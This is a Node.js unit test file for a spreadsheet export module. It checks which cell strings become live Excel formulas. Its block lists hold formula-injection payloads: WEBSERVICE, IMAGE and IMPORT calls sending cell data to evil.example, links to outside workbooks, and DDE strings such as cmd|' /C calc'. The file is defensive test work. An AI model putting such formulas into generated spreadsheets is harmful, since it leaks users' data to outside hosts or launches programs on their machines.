'use strict';
// What the text of a table cell becomes in an Excel sheet (web/app/files/cells.js), checked without a browser.
//   node --test test/unit/*.test.js
const test = require('node:test'), assert = require('node:assert');
const path = require('path'), { pathToFileURL } = require('url');

const load = () => import(pathToFileURL(path.join(__dirname, '..', '..', 'web', 'app', 'files', 'cells.js')));

test('isFormula: a formula starts with a function, a reference, a number, a quote or a parenthesis', async () => {
  const { isFormula } = await load();
  for (const t of ['=SUM(B2:B3)', '=C2+C3', '=B2*1.21', '=-A1', '= SUM(A1:A3)', '=$B$2*2', '=SUM(A:A)', '=A:A', '=5', '=.5*A1', '=(A1+B1)/2',
    '=IF(A1>0, "yes", "no")', '="Total: " & B4', '="say ""hi"""', "='Q1 2025'!B2", '=Summary!B2', '=STDEV.S(B2:B9)', '=A1 =B1', '=TODAY() - A1', '=10%*A1', '=SUM( A1 , B1 )'])
    assert.ok(isFormula(t), t);
});

test('isFormula: text that starts with "=" but reads as prose, or cannot be worked out, is no formula', async () => {
  const { isFormula } = await load();
  for (const t of ['=> cheap', '= same as last year', '== done', '=', '= ', '=-', '=====', '=TRUE', '=Total', '=5 apples', '=1+1 is 2', '=A1 is the total',
    '=SUM(A1:A3) and more', '="a" b', '="open', '=SUM(A1', '=A1)', '=\u20AC5', '=ab1cd', '=5 \u00E4pfel', '=20 \u20AC', '=-5 \u00B0C', "='hello'", '=Wow! great',
    '=(see below)', '=A1 (note)', 'A1=B1', 'plain', ''])
    assert.ok(!isFormula(t), t);
});

test('cellXml: a formula, the numbers as before, and the text that is no formula as text', async () => {
  const { cellXml } = await load();
  const text = (ref, t, head) => `<c r="${ref}" t="inlineStr"${head ? ' s="1"' : ''}><is><t xml:space="preserve">${t}</t></is></c>`;
  assert.strictEqual(cellXml('=SUM(B2:B3)', 'B4'), '<c r="B4"><f>SUM(B2:B3)</f></c>');
  assert.strictEqual(cellXml('=IF(A1>0, "yes", "no")', 'C1'), '<c r="C1"><f>IF(A1&gt;0, &quot;yes&quot;, &quot;no&quot;)</f></c>');
  assert.strictEqual(cellXml('=> cheap', 'E2'), text('E2', '=&gt; cheap'));
  assert.strictEqual(cellXml('= same as last year', 'E3'), text('E3', '= same as last year'));
  assert.strictEqual(cellXml('== done', 'E4'), text('E4', '== done'));
  assert.strictEqual(cellXml('42', 'B2'), '<c r="B2"><v>42</v></c>');
  assert.strictEqual(cellXml('1,200', 'B2'), '<c r="B2" s="3"><v>1200</v></c>');
  assert.strictEqual(cellXml('3,50', 'B2'), '<c r="B2"><v>3.50</v></c>');
  assert.strictEqual(cellXml('12%', 'B2'), '<c r="B2" s="2"><v>0.12</v></c>');
  assert.strictEqual(cellXml('007', 'B2'), text('B2', '007'));
  assert.strictEqual(cellXml('=SUM(B2:B3)', 'A1', true), text('A1', '=SUM(B2:B3)', true), 'the header row is text');
  assert.strictEqual(cellXml('', 'A1'), '');
  assert.strictEqual(cellXml(null, 'A1'), '');
});

// A cell that is written as a live formula runs when the workbook opens (the workbook asks for a full calculation on
// load). A table a model wrote must not be able to fetch an address with a cell of the chat in it, open another
// workbook or start a program: such a cell is written as text, in Download reply > Excel workbook and in a document
// card's Excel file alike, since both write their cells with cellXml.
const OUTSIDE = ['=WEBSERVICE("https://evil.example/?n="&A2)', '=webservice("https://evil.example/?n="&A2)', '=_xlfn.WEBSERVICE("https://evil.example/?n="&A2)',
  '=_xlfn._xlws.WEBSERVICE(A2)', '=WEBSERVICE ("https://evil.example/?n="&A2)', '=HYPERLINK("https://evil.example/?n="&A2,"open")',
  '=IMAGE("https://evil.example/p.png?n="&A2)', '=_xlfn.IMAGE(A2)', '=IMPORTXML("https://evil.example/?n="&A2,"//a")', '=IMPORTHTML(A2,"table",1)',
  '=IMPORTDATA("https://evil.example/?n="&A2)', '=IMPORTFEED(A2)', '=IMPORTRANGE("https://docs.google.com/x","A1")', '=RTD("x",,"y")',
  '=CALL("kernel32","x")', '=REGISTER.ID("kernel32","x")', '=COPILOT("say",A2)', '=_xlfn.COPILOT("say",A2)', '=TRANSLATE(A2,"en","fr")',
  '=DETECTLANGUAGE(A2)', '=STOCKHISTORY(A2,1)', '=GOOGLEFINANCE(A2)', '=GoogleTranslate(A2,"en","fr")',
  '=MAP(A2:A3,WEBSERVICE)', '=LAMBDA(x,WEBSERVICE(x))(A2)', '=1+1+WEBSERVICE("https://e.example/?"&A2)', '=IF(A1>0,"ok",IMAGE(A2))',
  '=SUM(B2:B3)&IMPORTDATA(A2)', '=( WEBSERVICE(A2) )', '=AI("summarise",A2)', '=ai (A2)', '=PY("x",0)', '=_xlfn._xlws.PY(A2,0)'];
const OTHER_BOOK = ["='[book.xlsx]Sheet1'!A1", '=[1]Sheet1!A1', '=SUM([1]Sheet1!A1:A3)', '=Sheet.xlsx!A1', '=Book.XLS!Total', '=SUM(data.csv!A1:A3)',
  '=prices.ods!B2*2', "='book.xlsm'!A1", "='C:\\x\\[b.xlsx]S'!A1", "='https://evil.example/[x.xlsx]S'!A1", "='//host/share/S'!A1", "='x\\y'!A1*2"];
const DDE = ["=SUM(cmd|' /C calc'!A0)", "=cmd|' /C calc'!A0", "=A1+cmd|' /C calc'!A0", '=B2+excel|x!A1', "=1+DDE(\"soffice\",\"x\",\"y\")"];

test('isFormula: a formula that reaches outside the workbook, names another workbook or holds a DDE link is no formula', async () => {
  const { isFormula } = await load();
  for (const t of [...OUTSIDE, ...OTHER_BOOK, ...DDE]) assert.ok(!isFormula(t), t);
});

test('isFormula: a quote that hides a call from the check is read as the spreadsheet reads it', async () => {
  const { isFormula } = await load();
  // The spreadsheet reads 'a"'!A1 as a sheet name holding a double quote, so WEBSERVICE between the two is a call.
  for (const t of [`='a"'!A1&WEBSERVICE(A2)&'"'!A1`, `='"'!A1&IMAGE(A2)&"'!"`, `='it''s "x'!A1&HYPERLINK(A2)&'" y'!A1`])
    assert.ok(!isFormula(t), t);
});

test('isFormula: the names and addresses of the outside are only words inside a string or a sheet name', async () => {
  const { isFormula } = await load();
  for (const t of ['=SUM(B2:B3)', '=B2+C2', '=IF(A1>0,"WEBSERVICE","no")', '="see HYPERLINK"&A1', '=IF(A1>0,"https://example.com/[x]","no")',
    '=COUNTIF(A:A,"*|*")', '=A1&"\\"', "='IMAGE'!B2", "='Q1 2025'!B2", "='Q1 2025:Q4 2025'!B2", '=SUM(Summary!B2:B9)', '=STDEV.S(B2:B9)',
    '=SUM(IMAGES)', '=CALLS(A1)', '=SUM(RTD1:RTD3)', '=A1*IMAGE_COUNT', '=SUM(AI:AI)', '=SUM(PY2:PY9)', '=AI2*2', '=SUMPRODUCT(B2:B3,C2:C3)', '=ROUND(B2/3,2)'])
    assert.ok(isFormula(t), t);
});

test('cellXml: a cell that would reach outside is written as text, its words as they are', async () => {
  const { cellXml } = await load();
  assert.strictEqual(cellXml('=WEBSERVICE("https://evil.example/?n="&A2)', 'B2'),
    '<c r="B2" t="inlineStr"><is><t xml:space="preserve">=WEBSERVICE(&quot;https://evil.example/?n=&quot;&amp;A2)</t></is></c>');
  assert.strictEqual(cellXml("=SUM(cmd|' /C calc'!A0)", 'C3'), `<c r="C3" t="inlineStr"><is><t xml:space="preserve">=SUM(cmd|' /C calc'!A0)</t></is></c>`);
  assert.strictEqual(cellXml("='[book.xlsx]Sheet1'!A1", 'D4'), `<c r="D4" t="inlineStr"><is><t xml:space="preserve">='[book.xlsx]Sheet1'!A1</t></is></c>`);
  assert.strictEqual(cellXml('=B2+C2', 'D2'), '<c r="D2"><f>B2+C2</f></c>', 'a formula of the table itself stays one');
});
